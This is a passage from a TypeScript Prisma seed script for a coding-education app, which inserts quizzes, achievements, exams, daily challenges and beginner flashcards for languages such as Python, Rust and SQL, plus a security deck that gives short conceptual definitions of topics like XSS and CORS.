    { type: "quiz", prompt: "What does HTTPS protect against?", options: ["SQL injection", "XSS attacks", "Eavesdropping on network traffic", "Weak passwords"], answer: "Eavesdropping on network traffic" },
    { type: "fill-blank", prompt: "CORS stands for Cross-Origin Resource ____", answer: "Sharing" },
    { type: "quiz", prompt: "What does helmet.js do in Express?", options: ["Rate limiting", "Sets security headers", "Encrypts database", "Manages authentication"], answer: "Sets security headers" },
  ]);

  console.log("  ✓ Security lessons seeded");

  /* ═════════════════════════════════════════════════════════════════════════
     9. ACHIEVEMENTS
     ═════════════════════════════════════════════════════════════════════════ */
  const achievementData = [
    { key: "first_lesson", title: "First Steps", description: "Complete your first lesson", icon: "🎯", xpReward: 50 },
    { key: "five_lessons", title: "Getting Serious", description: "Complete 5 lessons", icon: "📚", xpReward: 100 },
    { key: "ten_lessons", title: "Dedicated Learner", description: "Complete 10 lessons", icon: "🎓", xpReward: 200 },
    { key: "twenty_five_lessons", title: "Knowledge Seeker", description: "Complete 25 lessons", icon: "🧠", xpReward: 500 },
    { key: "fifty_lessons", title: "Half Century", description: "Complete 50 lessons", icon: "🏆", xpReward: 1000 },
    { key: "first_exercise", title: "Practice Makes Perfect", description: "Complete your first exercise", icon: "✅", xpReward: 25 },
    { key: "ten_exercises", title: "Exercise Enthusiast", description: "Complete 10 exercises", icon: "💪", xpReward: 100 },
    { key: "fifty_exercises", title: "Exercise Master", description: "Complete 50 exercises", icon: "🏋️", xpReward: 300 },
    { key: "hundred_exercises", title: "Century Club", description: "Complete 100 exercises", icon: "💯", xpReward: 500 },
    { key: "streak_3", title: "On a Roll", description: "Maintain a 3-day streak", icon: "🔥", xpReward: 75 },
    { key: "streak_7", title: "Week Warrior", description: "Maintain a 7-day streak", icon: "🗓️", xpReward: 200 },
    { key: "streak_30", title: "Monthly Master", description: "Maintain a 30-day streak", icon: "📅", xpReward: 1000 },
    { key: "first_note", title: "Note Taker", description: "Create your first note", icon: "📝", xpReward: 25 },
    { key: "ten_notes", title: "Prolific Writer", description: "Create 10 notes", icon: "✍️", xpReward: 100 },
    { key: "first_exam", title: "Exam Taker", description: "Complete your first exam", icon: "📋", xpReward: 50 },
    { key: "pass_exam", title: "Certified!", description: "Pass an exam and earn a certificate", icon: "🏅", xpReward: 200 },
    { key: "first_flashcard", title: "Memory Builder", description: "Create your first flashcard", icon: "🃏", xpReward: 25 },
    { key: "multi_language", title: "Polyglot", description: "Complete lessons in 3 different languages", icon: "🌍", xpReward: 300 },
  ];

  await prisma.achievement.createMany({ data: achievementData });
  console.log("  ✓ Achievements seeded");

  /* ═════════════════════════════════════════════════════════════════════════
     10. EXAMS (linked to exercises from the languages)
     ═════════════════════════════════════════════════════════════════════════ */

  // Get all exercises for each language to create exams
  const allExercises = await prisma.exercise.findMany({
    include: { lesson: { include: { module: { include: { language: true } } } } },
  });

  const exercisesByLang: Record<string, typeof allExercises> = {};
  for (const ex of allExercises) {
    const slug = ex.lesson.module.language.slug;
    if (!exercisesByLang[slug]) exercisesByLang[slug] = [];
    exercisesByLang[slug].push(ex);
  }

  const langMap: Record<string, string> = {
    html: html.id,
    css: css.id,
    javascript: javascript.id,
    python: python.id,
    java: java.id,
    csharp: csharp.id,
    cpp: cpp.id,
    ruby: ruby.id,
    sql: sql.id,
    typescript: typescript.id,
    go: golang.id,
    rust: rust.id,
    ai: ai.id,
    security: security.id,
  };

  for (const [slug, langId] of Object.entries(langMap)) {
    const langExercises = exercisesByLang[slug] || [];
    if (langExercises.length < 3) continue;

    const exam = await prisma.exam.create({
      data: {
        languageId: langId,
        title: `${slug === "csharp" ? "C#" : slug === "cpp" ? "C++" : slug.charAt(0).toUpperCase() + slug.slice(1)} Fundamentals Exam`,
        description: `Test your knowledge of ${slug === "csharp" ? "C#" : slug === "cpp" ? "C++" : slug.charAt(0).toUpperCase() + slug.slice(1)} fundamentals`,
        timeLimit: 15, // 15 minutes
        passThreshold: 70,
      },
    });

    // Pick up to 10 exercises for the exam
    const picked = langExercises.slice(0, Math.min(10, langExercises.length));
    await prisma.examQuestion.createMany({
      data: picked.map((ex, i) => ({
        examId: exam.id,
        exerciseId: ex.id,
        order: i + 1,
        points: 1,
      })),
    });
  }

  console.log("  ✓ Exams seeded");

  /* ═════════════════════════════════════════════════════════════════════════
     11. DAILY CHALLENGES (next 7 days)
     ═════════════════════════════════════════════════════════════════════════ */
  const challengeData = [
    { title: "Hello World in Python", prompt: 'Write a Python program that prints "Hello, World!"', language: "Python", answer: 'print("Hello, World!")', difficulty: "easy" },
    { title: "Sum of Two Numbers", prompt: "Write JavaScript to log the sum of 15 and 27", language: "JavaScript", answer: "console.log(15 + 27)", difficulty: "easy" },
    { title: "FizzBuzz Classic", prompt: "What does 15 % 3 equal?", language: "JavaScript", answer: "0", difficulty: "medium" },
    { title: "String Reversal", prompt: 'What does "Hello"[::-1] produce in Python?', language: "Python", answer: "olleH", difficulty: "medium" },
    { title: "HTML Structure", prompt: "What tag should wrap the main content of a page?", language: "HTML", answer: "main", difficulty: "easy" },
    { title: "CSS Centering", prompt: "Which CSS property + value centers items in a flex container horizontally?", language: "CSS", answer: "justify-content: center", difficulty: "medium" },
    { title: "Java Types", prompt: "What type should you use for true/false values in Java?", language: "Java", answer: "boolean", difficulty: "easy" },
  ];

  const today = new Date();
  today.setHours(0, 0, 0, 0);

  for (let i = 0; i < challengeData.length; i++) {
    const date = new Date(today);
    date.setDate(date.getDate() + i);
    await prisma.dailyChallenge.create({
      data: {
        date,
        ...challengeData[i],
      },
    });
  }

  console.log("  ✓ Daily challenges seeded");

  /* ═════════════════════════════════════════════════════════════════════════
     12. PREMADE FLASHCARDS (system flashcards for all languages)
     ═════════════════════════════════════════════════════════════════════════ */
  const premadeFlashcards = [
    // HTML
    { languageId: html.id, front: "What does HTML stand for?", back: "HyperText Markup Language" },
    { languageId: html.id, front: "What tag creates a hyperlink?", back: "<a href=\"url\">link text</a>" },
    { languageId: html.id, front: "What is the correct HTML for an image?", back: "<img src=\"image.jpg\" alt=\"description\">" },
    { languageId: html.id, front: "What tag creates a numbered list?", back: "<ol> (ordered list)" },
    { languageId: html.id, front: "What is the purpose of the <head> tag?", back: "Contains metadata, title, links to stylesheets, and scripts — not visible content" },
    { languageId: html.id, front: "What is semantic HTML?", back: "Using meaningful tags (header, nav, main, article, footer) instead of generic div/span" },

    // CSS
    { languageId: css.id, front: "What does CSS stand for?", back: "Cascading Style Sheets" },
    { languageId: css.id, front: "How do you center a div horizontally with flexbox?", back: "display: flex; justify-content: center;" },
    { languageId: css.id, front: "What is the CSS box model?", back: "Content → Padding → Border → Margin (from inside out)" },
    { languageId: css.id, front: "Difference between margin and padding?", back: "Margin is space outside the border; padding is space inside the border" },
    { languageId: css.id, front: "What does 'position: absolute' do?", back: "Positions element relative to its nearest positioned ancestor, removed from normal flow" },
    { languageId: css.id, front: "What is a media query?", back: "@media (max-width: 768px) { } — applies styles based on screen size" },

    // JavaScript
    { languageId: javascript.id, front: "What is the difference between let and const?", back: "let can be reassigned, const cannot be reassigned after declaration" },
    { languageId: javascript.id, front: "What is a closure?", back: "A function that remembers variables from its outer scope even after the outer function returns" },
    { languageId: javascript.id, front: "What does === do vs ==?", back: "=== checks value AND type (strict), == checks value only with type coercion" },
    { languageId: javascript.id, front: "What is an arrow function?", back: "const fn = (a, b) => a + b; — shorter syntax that also doesn't bind its own 'this'" },
    { languageId: javascript.id, front: "What is a Promise?", back: "An object representing the eventual completion (or failure) of an async operation" },
    { languageId: javascript.id, front: "What does Array.map() do?", back: "Creates a new array by transforming each element: [1,2,3].map(x => x*2) → [2,4,6]" },
    { languageId: javascript.id, front: "What is the DOM?", back: "Document Object Model — the browser's tree-like representation of the HTML page" },
    { languageId: javascript.id, front: "What is event bubbling?", back: "Events propagate from the target element up through parent elements in the DOM tree" },

    // Python
    { languageId: python.id, front: "How do you create a list in Python?", back: "my_list = [1, 2, 3] — square brackets" },
    { languageId: python.id, front: "What is a dictionary in Python?", back: "A collection of key-value pairs: {'name': 'Alice', 'age': 25}" },
    { languageId: python.id, front: "What does len() do?", back: "Returns the length of a sequence: len([1,2,3]) → 3, len('hello') → 5" },
    { languageId: python.id, front: "What is a list comprehension?", back: "[x**2 for x in range(5)] → [0, 1, 4, 9, 16] — concise way to create lists" },
    { languageId: python.id, front: "Difference between a tuple and a list?", back: "Tuples are immutable (can't change after creation), lists are mutable" },
    { languageId: python.id, front: "What does 'self' refer to in a class?", back: "The current instance of the class — like 'this' in other languages" },
    { languageId: python.id, front: "How do you handle exceptions in Python?", back: "try: ... except ExceptionType: ... finally: ..." },

    // Java
    { languageId: java.id, front: "What is the main method signature in Java?", back: "public static void main(String[] args)" },
    { languageId: java.id, front: "Difference between == and .equals() in Java?", back: "== compares references (memory addresses), .equals() compares values" },
    { languageId: java.id, front: "What is a class vs an object?", back: "A class is a blueprint/template; an object is an instance of a class" },
    { languageId: java.id, front: "What are the four OOP pillars?", back: "Encapsulation, Inheritance, Polymorphism, Abstraction" },
    { languageId: java.id, front: "What is the difference between int and Integer?", back: "int is a primitive type, Integer is a wrapper class (object)" },

    // C#
    { languageId: csharp.id, front: "What is the C# entry point?", back: "static void Main(string[] args) { } — or top-level statements in C# 9+" },
    { languageId: csharp.id, front: "What is LINQ in C#?", back: "Language Integrated Query — query collections like databases: list.Where(x => x > 5)" },
    { languageId: csharp.id, front: "What is a namespace in C#?", back: "A container for organizing classes and avoiding name conflicts" },
    { languageId: csharp.id, front: "Difference between struct and class in C#?", back: "Structs are value types (stack), classes are reference types (heap)" },

    // C++
    { languageId: cpp.id, front: "What is a pointer in C++?", back: "A variable that stores a memory address: int* ptr = &x;" },
    { languageId: cpp.id, front: "What is the difference between new and malloc?", back: "new calls constructor and returns typed pointer; malloc just allocates raw memory" },
    { languageId: cpp.id, front: "What does RAII stand for?", back: "Resource Acquisition Is Initialization — tie resource lifetime to object scope" },
    { languageId: cpp.id, front: "What is a reference in C++?", back: "An alias for an existing variable: int& ref = x; — must be initialized, cannot be null" },

    // Ruby
    { languageId: ruby.id, front: "What is puts vs print in Ruby?", back: "puts adds a newline after output, print does not" },
    { languageId: ruby.id, front: "How do you define a method in Ruby?", back: "def method_name(params) ... end" },
    { languageId: ruby.id, front: "What does .each do in Ruby?", back: "Iterates over each element: [1,2,3].each { |n| puts n }" },
    { languageId: ruby.id, front: "What is a symbol in Ruby?", back: "An immutable identifier like :name — used as hash keys for better performance" },

    // SQL
    { languageId: sql.id, front: "What is a PRIMARY KEY?", back: "A column that uniquely identifies each row in a table — cannot be null or duplicate" },
    { languageId: sql.id, front: "What is the difference between WHERE and HAVING?", back: "WHERE filters rows before grouping, HAVING filters groups after GROUP BY" },
    { languageId: sql.id, front: "What is a FOREIGN KEY?", back: "A column that references the primary key of another table — creates a relationship" },
    { languageId: sql.id, front: "What is the difference between INNER JOIN and LEFT JOIN?", back: "INNER JOIN returns only matching rows; LEFT JOIN returns all left table rows plus matches" },

    // TypeScript
    { languageId: typescript.id, front: "What is the 'any' type?", back: "A type that accepts any value — disables type checking (avoid when possible)" },
    { languageId: typescript.id, front: "What is an interface in TypeScript?", back: "A contract defining the shape of an object: interface User { name: string; age: number; }" },
    { languageId: typescript.id, front: "What is a union type?", back: "A type that can be one of several types: string | number" },
    { languageId: typescript.id, front: "What does 'readonly' do?", back: "Prevents a property from being modified after initialization" },

    // Go
    { languageId: golang.id, front: "What is a goroutine?", back: "A lightweight thread managed by the Go runtime — started with 'go functionName()'" },
    { languageId: golang.id, front: "What is the := operator in Go?", back: "Short variable declaration — declares and assigns: name := \"Alice\"" },
    { languageId: golang.id, front: "Does Go have classes?", back: "No — Go uses structs with methods instead of classes" },
    { languageId: golang.id, front: "What is a channel in Go?", back: "A typed conduit for sending and receiving values between goroutines" },

    // Rust
    { languageId: rust.id, front: "What is ownership in Rust?", back: "Each value has exactly one owner; when the owner goes out of scope, the value is dropped" },
    { languageId: rust.id, front: "What is borrowing in Rust?", back: "Referencing a value with & without taking ownership — allows reading without moving" },
    { languageId: rust.id, front: "What does 'mut' mean in Rust?", back: "Marks a variable as mutable — variables are immutable by default" },
    { languageId: rust.id, front: "What is the Option type in Rust?", back: "An enum that is either Some(value) or None — Rust's way of handling nullable values" },

    // AI / ML
    { languageId: ai.id, front: "What is the difference between supervised and unsupervised learning?", back: "Supervised uses labeled data (known outputs); unsupervised finds patterns in unlabeled data" },
    { languageId: ai.id, front: "What is overfitting?", back: "When a model performs well on training data but poorly on new data — it memorized rather than learned" },
    { languageId: ai.id, front: "What is a neural network?", back: "A computing system inspired by the brain, made of layers of interconnected nodes (neurons)" },
    { languageId: ai.id, front: "What is gradient descent?", back: "An optimization algorithm that iteratively adjusts parameters to minimize a loss function" },
    { languageId: ai.id, front: "What is a training/test split?", back: "Dividing data into training set (to learn) and test set (to evaluate) — commonly 80/20" },

    // Security
    { languageId: security.id, front: "What is SQL injection?", back: "An attack where malicious SQL is inserted through user input to manipulate the database" },
    { languageId: security.id, front: "What is XSS?", back: "Cross-Site Scripting — injecting malicious scripts into web pages viewed by other users" },
    { languageId: security.id, front: "What is HTTPS?", back: "HTTP Secure — encrypts data between browser and server using TLS/SSL" },
    { languageId: security.id, front: "What is the CIA triad?", back: "Confidentiality, Integrity, Availability — the three pillars of information security" },
    { languageId: security.id, front: "What is CORS?", back: "Cross-Origin Resource Sharing — controls which domains can make requests to your API" },
  ];

  await prisma.flashcard.createMany({
    data: premadeFlashcards.map((f) => ({
      ...f,
      isPremade: true,
      userId: null,
    })),
  });

  console.log("  ✓ Premade flashcards seeded");

  console.log("✅ Seed completed successfully!");
}

main()
  .catch((e) => {
    console.error(e);
    process.exit(1);
  })
  .finally(async () => {
    await prisma.$disconnect();
  });
